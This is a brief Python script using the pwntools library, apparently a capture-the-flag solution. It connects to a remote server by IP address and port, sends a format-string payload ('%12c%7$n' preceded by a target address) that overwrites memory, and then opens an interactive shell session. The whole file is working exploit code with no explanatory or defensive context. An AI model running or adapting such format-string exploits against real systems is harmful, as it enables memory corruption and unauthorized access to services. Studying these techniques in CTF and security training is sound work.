from pwn import*


#p=process('./pwn')
p=remote('124.223.158.81',28268)
payload=p32(0x0804A030)+b'%12c%7$n'

p.sendline(payload)

p.interactive()
